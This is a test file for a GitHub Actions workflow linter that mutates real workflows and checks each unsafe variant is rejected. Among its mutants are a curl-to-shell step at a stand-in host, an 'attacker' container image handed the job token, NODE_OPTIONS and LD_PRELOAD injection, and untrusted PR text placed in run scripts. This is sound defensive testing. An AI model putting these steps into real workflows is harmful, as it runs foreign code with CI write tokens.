import { readdirSync } from "node:fs";
import path from "node:path";
import yaml from "js-yaml";
import { describe, expect, it } from "vitest";
import { listRepoFiles, readRepoFile, repoRoot } from "./repo";
import { isWorkflowFileName, lintM5BuiltChecks, lintSecretScanWorkflow, lintWebsiteGate, lintWorkflow, triggersOf, usesOf } from "./workflows";

const SHA = "11d5960a326750d5838078e36cf38b85af677262";

const goodWorkflow = `
name: ok
on:
  push:
  pull_request:
permissions:
  contents: read
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@${SHA} # v4.4.0
        with:
          persist-credentials: false
      - run: echo hello
`;

describe("62g workflow lint: the rules themselves (break-it)", () => {
  it("accepts a clean workflow", () => {
    expect(lintWorkflow("good.yml", goodWorkflow)).toEqual([]);
  });

  it("rejects pull_request_target", () => {
    const bad = goodWorkflow.replace("pull_request:", "pull_request_target:");
    expect(lintWorkflow("bad.yml", bad).join("\n")).toMatch(/pull_request_target/);
  });

  it("rejects secrets.* in a pull-request workflow", () => {
    const bad = goodWorkflow + "      - run: echo ${{ secrets.SOMETHING }}\n";
    expect(lintWorkflow("bad.yml", bad).join("\n")).toMatch(/secrets\.\*/);
  });

  it("rejects a checkout that keeps the token (S-092 N1: persist-credentials must be false)", () => {
    const keep = goodWorkflow.replace("        with:\n          persist-credentials: false\n", "");
    expect(lintWorkflow("k.yml", keep).join("\n")).toMatch(/persist-credentials: false/);
    expect(lintWorkflow("k.yml", goodWorkflow.replace("persist-credentials: false", "persist-credentials: true")).join("\n")).toMatch(/persist-credentials: false/);
    for (const f of ["ci.yml", "secret-scan.yml"]) {
      const text = readRepoFile(`.github/workflows/${f}`);
      expect(lintWorkflow(f, text.replaceAll("persist-credentials: false", "persist-credentials: true")).join("\n"), f).toMatch(/persist-credentials/);
    }
  });

  it("rejects a movable tag, a branch name and a short SHA", () => {
    for (const ref of ["v4", "main", "11d5960"]) {
      const bad = goodWorkflow.replace(SHA, ref);
      expect(lintWorkflow("bad.yml", bad).join("\n"), ref).toMatch(/not pinned/);
    }
  });

  it("accepts a local action and a digest-pinned docker image, rejects an unpinned docker image", () => {
    const local = goodWorkflow + "      - uses: ./.github/actions/x\n";
    expect(lintWorkflow("l.yml", local)).toEqual([]);
    const digest = goodWorkflow + `      - uses: docker://alpine@sha256:${"a".repeat(64)}\n`;
    expect(lintWorkflow("d.yml", digest)).toEqual([]);
    const tag = goodWorkflow + "      - uses: docker://alpine:3\n";
    expect(lintWorkflow("t.yml", tag).join("\n")).toMatch(/not pinned/);
  });

  it("requires top-level permissions and rejects write", () => {
    expect(lintWorkflow("n.yml", goodWorkflow.replace("permissions:\n  contents: read\n", "")).join("\n")).toMatch(/no top-level/);
    expect(lintWorkflow("w.yml", goodWorkflow.replace("contents: read", "contents: write")).join("\n")).toMatch(/write/);
  });

  it("rejects untrusted text inside a run: script", () => {
    const bad = goodWorkflow + '      - run: echo "${{ github.event.pull_request.title }}"\n';
    expect(lintWorkflow("i.yml", bad).join("\n")).toMatch(/untrusted/);
    const bad2 = goodWorkflow + '      - run: git checkout ${{ github.head_ref }}\n';
    expect(lintWorkflow("i2.yml", bad2).join("\n")).toMatch(/untrusted/);
  });

  it("reports a YAML syntax error as a problem, not a crash", () => {
    expect(lintWorkflow("broken.yml", "on: [unclosed\n").join("\n")).toMatch(/does not parse/);
  });
});

describe("62a the secret-scan workflow rules (break-it)", () => {
  const scan = readRepoFile(".github/workflows/secret-scan.yml");

  it("the real workflow passes", () => {
    expect(lintSecretScanWorkflow("secret-scan.yml", scan)).toEqual([]);
  });

  it("fails if push gets a branch filter", () => {
    const bad = scan.replace("  push:\n", "  push:\n    branches: [main]\n");
    expect(lintSecretScanWorkflow("x.yml", bad).join("\n")).toMatch(/"branches" filter/);
  });

  it("fails on a shallow checkout, a missing canary, a missing schedule, a scan that honours allow-comments", () => {
    expect(lintSecretScanWorkflow("x.yml", scan.replace("fetch-depth: 0\n", "fetch-depth: 1\n")).join("\n")).toMatch(/fetch-depth: 0/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace("node scripts/secret-scan-canary.mjs", "echo skipped")).join("\n")).toMatch(/canary/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace(/ {2}schedule:\n.*\n/, "")).join("\n")).toMatch(/weekly schedule/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace(" --ignore-gitleaks-allow --log-opts", " --log-opts")).join("\n")).toMatch(/ignore-gitleaks-allow/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace("sha256sum -c -", "true")).join("\n")).toMatch(/checksum/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace("node scripts/scan-lockfile.mjs", "echo skipped")).join("\n")).toMatch(/lockfile scan/);
  });

  it("fails if the scan stops reading merge commits (S-092 R2: no -m) or stops reading every branch", () => {
    expect(scan).toContain('--log-opts="--all --full-history -m"');
    expect(lintSecretScanWorkflow("x.yml", scan.replace(' --log-opts="--all --full-history -m"', "")).join("\n")).toMatch(/no -m in --log-opts/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace('--log-opts="--all --full-history -m"', '--log-opts="--all --full-history --cc"')).join("\n")).toMatch(/no -m in --log-opts/);
    expect(lintSecretScanWorkflow("x.yml", scan.replace('--log-opts="--all --full-history -m"', '--log-opts="--full-history -m"')).join("\n")).toMatch(/no --all in --log-opts/);
  });
});

describe("62g the real workflows in this repository", () => {
  const dir = path.join(repoRoot, ".github", "workflows");
  const files = readdirSync(dir).filter(isWorkflowFileName);

  it("S-275 L4: the file filter ignores case (a `.YML` or `.Yaml` file is linted too, nothing that is not a yml/yaml file is)", () => {
    for (const f of ["x.yml", "x.yaml", "x.YML", "x.YAML", "x.Yml", "pages.yml"]) expect(isWorkflowFileName(f), f).toBe(true);
    for (const f of ["x.yml.bak", "x.txt", "yml", "x.yml ", "x.ymll", "README.md", ""]) expect(isWorkflowFileName(f), f).toBe(false);
  });

  it("finds the workflows", () => {
    expect(files).toContain("secret-scan.yml");
    expect(files).toContain("ci.yml");
  });

  for (const file of files) {
    it(`${file} passes the lint (pinned to commit SHAs, read-only token, no pull_request_target, no secrets in PR workflows)`, () => {
      expect(lintWorkflow(`.github/workflows/${file}`, readRepoFile(`.github/workflows/${file}`))).toEqual([]);
    });
  }

  it("break-it: the CI file as it was before S2b (movable @v4 tags) is rejected", () => {
    const old = readRepoFile(".github/workflows/ci.yml").replace(/@[0-9a-f]{40} # v4\.4\.0/g, "@v4");
    const problems = lintWorkflow("ci.yml", old);
    expect(problems.length).toBeGreaterThan(0);
    expect(problems.join("\n")).toMatch(/uses: actions\/checkout@v4" is not pinned/);
  });

  it("every pinned action carries its version in a comment (so Dependabot and humans can read it)", () => {
    for (const file of files) {
      const lines = readRepoFile(`.github/workflows/${file}`).split("\n").filter((l) => /^\s*-?\s*uses:\s*[\w.-]+\/[\w./-]+@[0-9a-f]{40}/.test(l));
      for (const l of lines) expect(l, `${file}: ${l.trim()}`).toMatch(/# v?\d+(\.\d+)*/);
    }
  });
});

describe("17.4 Dependabot", () => {
  const cfg = yaml.load(readRepoFile(".github/dependabot.yml")) as { version: number; updates: { "package-ecosystem": string; directory: string; schedule: { interval: string } }[] };

  it("watches GitHub Actions, npm, the Dockerfile and docker-compose, weekly", () => {
    expect(cfg.version).toBe(2);
    const ecos = cfg.updates.map((u) => u["package-ecosystem"]).sort();
    expect(ecos).toEqual(["docker", "docker-compose", "github-actions", "npm"]);
    for (const u of cfg.updates) {
      expect(u.directory).toBe("/");
      expect(u.schedule.interval).toBe("weekly");
    }
  });
});

describe("67 install from the lockfile only", () => {
  it("package-lock.json is committed and the Dockerfile and every workflow install with `npm ci` (never `npm install`)", () => {
    expect(listRepoFiles()).toContain("package-lock.json");
    const sources = [readRepoFile("Dockerfile"), ...readdirSync(path.join(repoRoot, ".github", "workflows")).map((f) => readRepoFile(`.github/workflows/${f}`))];
    for (const s of sources) {
      expect(s).not.toMatch(/^\s*(RUN|run:|-\s*run:)?\s*npm (install|i)\b/m);
    }
    expect(readRepoFile("Dockerfile")).toMatch(/RUN npm ci/);
  });
});

describe("S-135 F4: the M5 built-server gates (tests 58, 60, 64) run in CI, not only by hand", () => {
  const ci = readRepoFile(".github/workflows/ci.yml");
  const pkg = readRepoFile("package.json");

  it("the real ci.yml and package.json pass", () => {
    expect(lintM5BuiltChecks(ci, pkg)).toEqual([]);
  });

  it.each([
    ["the hosted gate with the real Docker build", "npm run check:hosted-gate -- --docker", /real Docker build/],
    ["the hosted gate canary", "npm run check:hosted-gate -- --canary", /hosted gate canary/],
    ["the built-server logging check", "npm run check:callback-logging\n", /built-server check/],
    ["the dev-server check", "npm run check:callback-logging -- --dev", /dev-server check/],
    ["the logging canary", "npm run check:callback-logging -- --canary", /logging canary/],
  ])("break-it: deleting the step for %s is reported", (_name, line, message) => {
    const mutated = ci.split("\n").map((l) => (l.trim() === `run: ${line.trim()}` ? l.replace("run: ", "run: echo removed # ") : l)).join("\n");
    expect(mutated).not.toBe(ci);
    expect(lintM5BuiltChecks(mutated, pkg).join("\n")).toMatch(message);
  });

  it("break-it: the clean build moved before the gate, or removed, is reported", () => {
    const removed = ci.replace("      - run: npm run build\n      - name: Built server", "      - run: echo no build\n      - name: Built server");
    expect(removed).not.toBe(ci);
    expect(lintM5BuiltChecks(removed, pkg).join("\n")).toMatch(/clean `npm run build`/);
  });

  it("break-it: a package.json script that points somewhere else is reported", () => {
    const bad = pkg.replace("node scripts/check-callback-logging.mjs", "node scripts/something-else.mjs");
    expect(bad).not.toBe(pkg);
    expect(lintM5BuiltChecks(ci, bad).join("\n")).toMatch(/check:callback-logging/);
  });

  it("break-it: a workflow with no such job at all is reported", () => {
    expect(lintM5BuiltChecks("name: x\non: push\njobs: {}\n", pkg).join("\n")).toMatch(/no job in ci\.yml runs/);
  });
});

// S-274 D-A (Daksh, 23 Dec 2026, option a): ONE named exception to "no write permission anywhere".
// File .github/workflows/pages.yml, job `deploy`, permissions `pages: write` + `id-token: write`, nothing else.
// Every wall around that exception is tested here, and each test names the one-line mutant of workflows.ts that it kills (see the S-274 report).
describe("S-274 D-A: the Pages deploy job is the only write permission allowed, and only exactly so", () => {
  const PAGES_PATH = ".github/workflows/pages.yml";
  const pages = readRepoFile(PAGES_PATH);
  // The deploy step is read from the real file, not typed here, so a Dependabot bump of deploy-pages (a new SHA) does not break these tests (S-275 L3).
  const deployLine = /^ {8}uses: (actions\/deploy-pages@[0-9a-f]{40}) (# .*)$/m.exec(pages);
  if (!deployLine) throw new Error("pages.yml has no pinned actions/deploy-pages line with a version comment");
  const DEPLOY_REF = deployLine[1];
  const DEPLOY_STEP = `      - id: deployment\n        uses: ${DEPLOY_REF} ${deployLine[2]}\n`;
  const DEPLOY_PERMS = "    permissions:\n      pages: write      # publish to Pages\n      id-token: write   # deploy-pages proves where it runs from (OIDC)\n";

  /** Replace exactly one occurrence, or fail loudly (a mutation that changes nothing proves nothing). */
  const swap = (text: string, from: string, to: string): string => {
    expect(text.split(from).length - 1, `anchor ${JSON.stringify(from.slice(0, 40))} must occur once`).toBe(1);
    return text.replace(from, () => to);
  };
  const joined = (name: string, text: string) => lintWorkflow(name, text).join("\n");

  it("pages.yml as it is passes, under its real repo path", () => {
    expect(pages).toContain(DEPLOY_PERMS);
    expect(lintWorkflow(PAGES_PATH, pages)).toEqual([]);
  });

  it("wall 1, file: the same text under any other name is rejected (bare name, another folder, another case, a backup copy, another file)", () => {
    for (const name of ["pages.yml", ".github/workflows/Pages.yml", ".github/workflows/pages.yml.bak", "x/.github/workflows/pages.yml", ".github/workflows/other.yml", "other.yml", "", "ci.yml"]) {
      expect(joined(name, pages), name).toMatch(/job "deploy" asks for a write permission/);
    }
  });

  it("wall 1, file: the real ci.yml and secret-scan.yml with the deploy permissions pasted into a job are rejected", () => {
    for (const f of ["ci.yml", "secret-scan.yml"]) {
      const p = `.github/workflows/${f}`;
      const text = readRepoFile(p);
      const wf = yaml.load(text) as { jobs: Record<string, unknown> };
      const firstJob = Object.keys(wf.jobs)[0];
      // put a job-level permissions block (the deploy one) right under the first job's key
      const bad = swap(text, `\n  ${firstJob}:\n`, `\n  ${firstJob}:\n${DEPLOY_PERMS}`);
      expect(joined(p, bad), f).toMatch(new RegExp(`job "${firstJob}" asks for a write permission`));
    }
  });

  it("wall 2, job: the same permissions in another job of pages.yml are rejected (a new job, and the build job)", () => {
    const extra = pages + "\n  publish:\n    needs: build\n    runs-on: ubuntu-latest\n" + DEPLOY_PERMS + "    steps:\n      - run: echo hi\n";
    expect(joined(PAGES_PATH, extra)).toMatch(/job "publish" asks for a write permission/);
    const buildGetsPages = swap(pages, "    permissions:\n      contents: read\n", "    permissions:\n      contents: read\n      pages: write\n");
    expect(joined(PAGES_PATH, buildGetsPages)).toMatch(/job "build" asks for a write permission/);
    const buildGetsOidc = swap(pages, "    permissions:\n      contents: read\n", "    permissions:\n      id-token: write\n");
    expect(joined(PAGES_PATH, buildGetsOidc)).toMatch(/job "build" asks for a write permission/);
  });

  it("wall 3, workflow level: a write at the top (pages, id-token, contents, write-all) is rejected, so the exception cannot be widened there", () => {
    for (const top of ["pages: write", "id-token: write", "contents: write"]) {
      const bad = swap(pages, "permissions: {}\n", `permissions:\n  ${top}\n`);
      expect(joined(PAGES_PATH, bad), top).toMatch(/asks for a write permission/);
    }
    expect(joined(PAGES_PATH, swap(pages, "permissions: {}\n", "permissions: write-all\n"))).toMatch(/asks for a write permission/);
    expect(joined(PAGES_PATH, swap(pages, "permissions: {}\n", ""))).toMatch(/no top-level/);
  });

  it("wall 4, contents: `contents: write` in the deploy job is rejected (alone, and next to the two allowed ones)", () => {
    const withContents = swap(pages, DEPLOY_PERMS, DEPLOY_PERMS + "      contents: write\n");
    expect(joined(PAGES_PATH, withContents)).toMatch(/job "deploy" must ask for exactly/);
    const onlyContents = swap(pages, DEPLOY_PERMS, "    permissions:\n      contents: write\n");
    expect(joined(PAGES_PATH, onlyContents)).toMatch(/job "deploy" must ask for exactly/);
  });

  it("wall 5, write-all: `permissions: write-all` (and `read-all`, an empty map, a list) in the deploy job is rejected", () => {
    for (const block of ["    permissions: write-all\n", "    permissions: read-all\n", "    permissions: {}\n", "    permissions:\n      - pages: write\n      - id-token: write\n"]) {
      expect(joined(PAGES_PATH, swap(pages, DEPLOY_PERMS, block)), block).toMatch(/job "deploy" (must ask for exactly|asks for a write)/);
    }
    expect(joined(PAGES_PATH, swap(pages, DEPLOY_PERMS, "    permissions: write-all\n"))).toMatch(/job "deploy"/);
  });

  it("wall 6, extra permission: any permission besides the two in the deploy job is rejected, written or read; one of the two missing is rejected too", () => {
    for (const extra of ["actions: write", "packages: write", "pull-requests: write", "contents: read"]) {
      const bad = swap(pages, DEPLOY_PERMS, DEPLOY_PERMS + `      ${extra}\n`);
      expect(joined(PAGES_PATH, bad), extra).toMatch(/job "deploy" must ask for exactly/);
    }
    const noOidc = swap(pages, DEPLOY_PERMS, "    permissions:\n      pages: write\n");
    expect(joined(PAGES_PATH, noOidc)).toMatch(/job "deploy" must ask for exactly/);
    const readOnly = swap(pages, DEPLOY_PERMS, "    permissions:\n      pages: write\n      id-token: read\n");
    expect(joined(PAGES_PATH, readOnly)).toMatch(/job "deploy" must ask for exactly/);
    const pagesRead = swap(pages, DEPLOY_PERMS, "    permissions:\n      pages: read\n      id-token: write\n");
    expect(joined(PAGES_PATH, pagesRead)).toMatch(/job "deploy" must ask for exactly/);
  });

  it("wall 7, job name: a renamed deploy job (publish, Deploy, deploy2, deploy-pages, deployer) is rejected", () => {
    for (const name of ["publish", "Deploy", "deploy2", "deploy-pages", "deployer", " deploy"]) {
      const bad = swap(pages, "\n  deploy:\n", `\n  "${name}":\n`);
      expect(joined(PAGES_PATH, bad), name).toMatch(/asks for a write permission/);
    }
  });

  it("wall 8, what the job runs: the deploy job with another step, a run script, a checkout, an extra `with` or a second action is rejected", () => {
    const step = DEPLOY_STEP;
    expect(pages).toContain(step);
    const co = "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n";
    const variants: Record<string, string> = {
      "a run script after": step + "      - run: echo hi\n",
      "a checkout before": co + step,
      "a second deploy action": step + DEPLOY_STEP.replace("      - id: deployment\n        uses", "      - uses"),
      "a run script instead": "      - run: curl https://example.invalid | sh\n",
      "another action instead": "      - id: deployment\n        uses: actions/upload-pages-artifact@fc324d3547104276b827a68afc52ff2a11cc49c9 # v5.0.0\n",
      "a `with:` on the deploy action": step + "        with:\n          token: ${{ github.token }}\n",
      "an `env:` on the deploy action": step + "        env:\n          X: y\n",
      "a run key on the same step": step + "        run: echo hi\n",
    };
    for (const [what, replacement] of Object.entries(variants)) {
      expect(joined(PAGES_PATH, swap(pages, step, replacement)), what).toMatch(/job "deploy" may only run/);
    }
    // a reusable workflow as the whole job, and no steps at all
    expect(joined(PAGES_PATH, swap(pages, step, ""))).toMatch(/job "deploy" may only run/);
    expect(joined(PAGES_PATH, swap(pages, "    needs: build\n    runs-on: ubuntu-latest\n    permissions:\n      pages", "    needs: build\n    uses: ./.github/workflows/other.yml\n    permissions:\n      pages"))).toMatch(/job "deploy" may only have the keys/);
  });

  // S-275 F1: the write job must not be able to run code in ANY other way than its one step. These shapes carry no `run:` and no checkout,
  // yet each one runs foreign code beside the write token (a node option, a container image, a service image, a self-hosted machine).
  const IMAGE = "ghcr.io/attacker/x@sha256:" + "a".repeat(64);
  const AFTER_NEEDS = "    needs: build\n";
  const KEYS_PROBLEM = /job "deploy" may only have the keys/;

  it("wall 9, job keys (S-275 F1): `container`, `services`, a job `env` (NODE_OPTIONS), `defaults`, `outputs`, `continue-on-error`, `if` and any other key on the deploy job are rejected", () => {
    const extras: Record<string, string> = {
      "container (the action runs inside an image someone else chose)": `    container:\n      image: ${IMAGE}\n`,
      "services (an image runs beside the job and can be handed the token)": `    services:\n      side:\n        image: ${IMAGE}\n        env:\n          T: \${{ github.token }}\n`,
      "env NODE_OPTIONS (runs a module inside the node action, before it, with the OIDC variables in view)": "    env:\n      NODE_OPTIONS: --import=data:text/javascript,console.log(1)\n",
      "env LD_PRELOAD": "    env:\n      LD_PRELOAD: /tmp/x.so\n",
      "defaults": "    defaults:\n      run:\n        shell: bash\n",
      "outputs": "    outputs:\n      x: y\n",
      "continue-on-error": "    continue-on-error: true\n",
      "if: false": "    if: false\n",
      "timeout-minutes": "    timeout-minutes: 5\n",
      "strategy": "    strategy:\n      matrix:\n        n: [1]\n",
      "a name": "    name: Deploy\n",
      "uses (a reusable workflow next to runs-on)": "    uses: ./.github/workflows/other.yml\n",
    };
    for (const [what, block] of Object.entries(extras)) {
      expect(joined(PAGES_PATH, swap(pages, AFTER_NEEDS, AFTER_NEEDS + block)), what).toMatch(KEYS_PROBLEM);
    }
  });

  it("wall 9, runs-on (S-275 F1/L3): the deploy job runs on `ubuntu-latest` only (not self-hosted, not another image, not a list, not missing)", () => {
    const from = "    runs-on: ubuntu-latest\n    permissions:\n      pages";
    for (const runsOn of ["self-hosted", "ubuntu-22.04", "[ubuntu-latest, self-hosted]", "windows-latest", "${{ vars.RUNNER }}"]) {
      const bad = swap(pages, from, `    runs-on: ${runsOn}\n    permissions:\n      pages`);
      expect(joined(PAGES_PATH, bad), runsOn).toMatch(KEYS_PROBLEM);
    }
    expect(joined(PAGES_PATH, swap(pages, from, "    permissions:\n      pages"))).toMatch(KEYS_PROBLEM);
  });

  it("wall 9, the allowed keys stay allowed: needs, runs-on, permissions, environment, steps (the real file has exactly those)", () => {
    const job = (yaml.load(pages) as { jobs: { deploy: Record<string, unknown> } }).jobs.deploy;
    expect(Object.keys(job).sort()).toEqual(["environment", "needs", "permissions", "runs-on", "steps"]);
    expect(job["runs-on"]).toBe("ubuntu-latest");
    expect(lintWorkflow(PAGES_PATH, pages)).toEqual([]);
  });

  it("wall 10, workflow level (S-275 F1): `env` (NODE_OPTIONS, LD_PRELOAD) and `defaults` at the top of pages.yml are rejected; the build job's own `env` stays allowed", () => {
    for (const block of ["env:\n  NODE_OPTIONS: --import=data:text/javascript,console.log(1)\n", "env:\n  LD_PRELOAD: /tmp/x.so\n", "env:\n", "env: {}\n", "defaults:\n  run:\n    shell: bash\n", "defaults:\n"]) {
      expect(joined(PAGES_PATH, swap(pages, "permissions: {}\n", "permissions: {}\n" + block)), block).toMatch(/workflow-level "(env|defaults)"/);
    }
    expect(pages).toContain("    env:\n      SITE_BASE_PATH: /spectravo");
    expect(lintWorkflow(PAGES_PATH, pages)).toEqual([]);
  });

  it("wall 10 is for pages.yml only: another workflow may have a top-level `env`", () => {
    const withEnv = goodWorkflow.replace("permissions:\n  contents: read\n", "permissions:\n  contents: read\nenv:\n  A: b\n");
    expect(withEnv).not.toBe(goodWorkflow);
    expect(lintWorkflow("good.yml", withEnv)).toEqual([]);
    expect(lintWorkflow(".github/workflows/secret-scan.yml", withEnv)).toEqual([]);
  });

  it("wall 8 (S-275 L1): look-alike action owners and names are rejected (evil/deploy-pages, actions/deploy-pages-x, a bare name, no @)", () => {
    const step = DEPLOY_STEP;
    const sha = "0123456789abcdef0123456789abcdef01234567";
    for (const uses of [`evil/deploy-pages@${sha}`, `actions/deploy-pages-x@${sha}`, `xactions/deploy-pages@${sha}`, `deploy-pages@${sha}`, "actions/deploy-pages", `actions/deploy-pages/sub@${sha}`]) {
      const bad = swap(pages, step, `      - id: deployment\n        uses: ${uses}\n`);
      expect(joined(PAGES_PATH, bad), uses).toMatch(/job "deploy" may only run/);
    }
  });

  it("wall 1 (S-275 L2): the file name is an exact match, not trimmed or normalised (trailing space, tab, newline, leading `./` or `/`, backslashes, double slash, `.yaml`)", () => {
    for (const name of [".github/workflows/pages.yml ", ".github/workflows/pages.yml\t", ".github/workflows/pages.yml\n", " .github/workflows/pages.yml", "./.github/workflows/pages.yml", "/.github/workflows/pages.yml", ".github\\workflows\\pages.yml", ".github//workflows/pages.yml", ".github/workflows/pages.yaml"]) {
      expect(joined(name, pages), JSON.stringify(name)).toMatch(/job "deploy" asks for a write permission/);
    }
  });

  it("the deploy action pin (S-275 L3, decision): the general rule holds, any 40-hex SHA of actions/deploy-pages passes, so a Dependabot bump needs no test edit; a short SHA or a tag does not", () => {
    const step = DEPLOY_STEP;
    const bumped = swap(pages, step, "      - id: deployment\n        uses: actions/deploy-pages@0123456789abcdef0123456789abcdef01234567 # v5.0.2\n");
    expect(lintWorkflow(PAGES_PATH, bumped)).toEqual([]);
    for (const ref of ["0123456789abcdef", "v5", "main"]) {
      expect(joined(PAGES_PATH, swap(pages, step, `      - id: deployment\n        uses: actions/deploy-pages@${ref}\n`)), ref).toMatch(/not pinned/);
    }
  });

  it("the deploy action stays pinned: a movable tag on it is rejected by the pin rule even inside the exception", () => {
    const bad = swap(pages, DEPLOY_REF, "actions/deploy-pages@v5");
    expect(joined(PAGES_PATH, bad)).toMatch(/not pinned/);
  });
});

describe("S-274 D-A: pages.yml itself", () => {
  const text = readRepoFile(".github/workflows/pages.yml");
  const wf = yaml.load(text) as Record<string, unknown>;
  const jobs = wf.jobs as Record<string, Record<string, unknown>>;

  it("has exactly the two jobs, build and deploy; deploy waits for build", () => {
    expect(Object.keys(jobs).sort()).toEqual(["build", "deploy"]);
    expect(jobs.deploy.needs).toBe("build");
  });

  it("grants nothing at the top, only `contents: read` to the build job, and exactly pages + id-token write to deploy", () => {
    expect(wf.permissions).toEqual({});
    expect(jobs.build.permissions).toEqual({ contents: "read" });
    expect(jobs.deploy.permissions).toEqual({ pages: "write", "id-token": "write" });
  });

  it("the build job (which runs npm and project code) has no write, no secrets.*, no id-token; its checkout keeps no token", () => {
    expect(JSON.stringify(jobs.build)).not.toMatch(/write/);
    expect(JSON.stringify(jobs.build)).not.toMatch(/id-token/);
    expect(text).not.toMatch(/secrets[.[]/);
    const steps = jobs.build.steps as { uses?: string; with?: Record<string, unknown> }[];
    const checkout = steps.filter((s) => s.uses?.startsWith("actions/checkout@"));
    expect(checkout).toHaveLength(1);
    expect(checkout[0].with?.["persist-credentials"]).toBe(false);
  });

  it("the deploy job runs one official action and nothing else", () => {
    const steps = jobs.deploy.steps as Record<string, unknown>[];
    expect(steps).toHaveLength(1);
    expect(Object.keys(steps[0]).sort()).toEqual(["id", "uses"]);
    expect(String(steps[0].uses)).toMatch(/^actions\/deploy-pages@[0-9a-f]{40}$/);
    expect(jobs.deploy.environment).toMatchObject({ name: "github-pages" });
  });

  it("every action in the file is an official actions/* one pinned to a 40-character SHA with a version comment", () => {
    const uses = usesOf(wf);
    expect(uses.length).toBe(4);
    for (const u of uses) expect(u, u).toMatch(/^actions\/[\w-]+@[0-9a-f]{40}$/);
    expect(lintWorkflow(".github/workflows/pages.yml", text).filter((p) => /pinned/.test(p))).toEqual([]);
    for (const l of text.split("\n").filter((x) => /^\s*-?\s*uses:/.test(x))) expect(l).toMatch(/# v\d+(\.\d+)*$/);
  });

  it("triggers are the ones S-217 approved: push to main (with the paths list) and a manual run; no pull_request, no pull_request_target, no schedule", () => {
    const triggers = triggersOf(wf);
    expect(Object.keys(triggers).sort()).toEqual(["push", "workflow_dispatch"]);
    expect((triggers.push as { branches: string[] }).branches).toEqual(["main"]);
    expect(Object.keys(triggers.push as object).sort()).toEqual(["branches", "paths"]);
    expect(triggers.workflow_dispatch).toBeNull();
  });
});

// S-309 N2: the report card's gate (check:record, next build, check:export) is three explicit workflow steps, read from the parsed YAML. The old gate was
// `prebuild`/`postbuild` npm hooks plus string matches; `npm_config_ignore_scripts=true` or `--ignore-scripts` switched the hooks off with every test green.
describe("S-309 N2: the website gate is three explicit steps, pinned by the workflow linter", () => {
  const PAGES = ".github/workflows/pages.yml";
  const CI = ".github/workflows/ci.yml";
  const files = { [PAGES]: readRepoFile(PAGES), [CI]: readRepoFile(CI) };
  const SPEC = { [PAGES]: { job: "build", beforeUpload: true }, [CI]: { job: "website", beforeUpload: false } };
  type Step = { run?: string; uses?: string; if?: string; shell?: string; env?: Record<string, unknown>; with?: Record<string, unknown>; "working-directory"?: string; "continue-on-error"?: unknown; [k: string]: unknown };
  type Wf = { env?: Record<string, unknown>; defaults?: unknown; jobs: Record<string, { steps: Step[]; [k: string]: unknown }> };
  /** Parse the real file, change it, write it back as YAML: a mutant of the real workflow, not of a string. */
  const mutate = (file: keyof typeof files, change: (wf: Wf, steps: Step[], gate: (cmd: string) => Step) => void): string => {
    const wf = yaml.load(files[file]) as Wf;
    const steps = wf.jobs[SPEC[file].job].steps;
    const gate = (cmd: string) => {
      const s = steps.find((x) => typeof x.run === "string" && x.run.trim() === cmd);
      if (!s) throw new Error(`${file} has no step \`${cmd}\``);
      return s;
    };
    change(wf, steps, gate);
    return yaml.dump(wf, { lineWidth: -1 });
  };
  const lint = (file: keyof typeof files, text: string) => lintWorkflow(file, text).join("\n");

  for (const file of [PAGES, CI] as const) {
    describe(file, () => {
      it("as it is: no problem, and the three steps are the whole gate (no `npm run build`, no lifecycle hook)", () => {
        expect(lintWorkflow(file, files[file])).toEqual([]);
        const steps = (yaml.load(files[file]) as Wf).jobs[SPEC[file].job].steps;
        expect(steps.map((s) => s.run).filter((r) => /check:|next build/.test(String(r ?? "")))).toEqual(["npm run check:record", "npx next build", "npm run check:export"]);
        expect(steps.some((s) => /npm run build\b/.test(String(s.run ?? "")))).toBe(false);
      });

      for (const cmd of ["npm run check:record", "npx next build", "npm run check:export"]) {
        it(`mutant: \`${cmd}\` is missing`, () => {
          expect(lint(file, mutate(file, (_w, steps, gate) => steps.splice(steps.indexOf(gate(cmd)), 1)))).toMatch(/exactly one step whose whole `run:` is/);
        });
        it(`mutant: \`${cmd}\` can never fail (|| true, || exit 0, a flag, a second command)`, () => {
          for (const tail of [" || true", " || exit 0", " --ignore-scripts", "; echo done", " | cat"]) {
            expect(lint(file, mutate(file, (_w, _s, gate) => { const g = gate(cmd); g.run = String(g.run).trim() + tail; })), tail).toMatch(/exactly one step whose whole `run:` is/);
          }
        });
        it(`mutant: \`${cmd}\` has continue-on-error, an \`if:\`, a shell or no working directory`, () => {
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate(cmd)["continue-on-error"] = true; }))).toMatch(/continue-on-error/);
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate(cmd)["continue-on-error"] = "${{ true }}"; }))).toMatch(/continue-on-error/);
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate(cmd).if = "always()"; }))).toMatch(/`if:`/);
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate(cmd).shell = "bash {0}"; }))).toMatch(/shell/);
          expect(lint(file, mutate(file, (_w, _s, gate) => { delete gate(cmd)["working-directory"]; }))).toMatch(/working-directory: website/);
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate(cmd)["working-directory"] = "."; }))).toMatch(/working-directory: website/);
        });
        it(`mutant: \`${cmd}\` is there twice (a second copy could be the one that is skipped)`, () => {
          expect(lint(file, mutate(file, (_w, steps, gate) => steps.push({ ...gate(cmd) })))).toMatch(/found 2/);
        });
      }

      it("mutant: the steps run in another order", () => {
        const text = mutate(file, (_w, steps, gate) => {
          const a = steps.indexOf(gate("npm run check:record"));
          const b = steps.indexOf(gate("npx next build"));
          [steps[a], steps[b]] = [steps[b], steps[a]];
        });
        expect(lint(file, text)).toMatch(/in this order/);
      });
      it("mutant: the whole job, or the workflow, has continue-on-error; the job has an `if:`", () => {
        const job = SPEC[file].job;
        expect(lint(file, mutate(file, (w) => { w.jobs[job]["continue-on-error"] = true; }))).toMatch(/continue-on-error/);
        expect(lint(file, mutate(file, (w) => { w.jobs[job].if = "github.event_name == 'never'"; }))).toMatch(/`if:`/);
      });
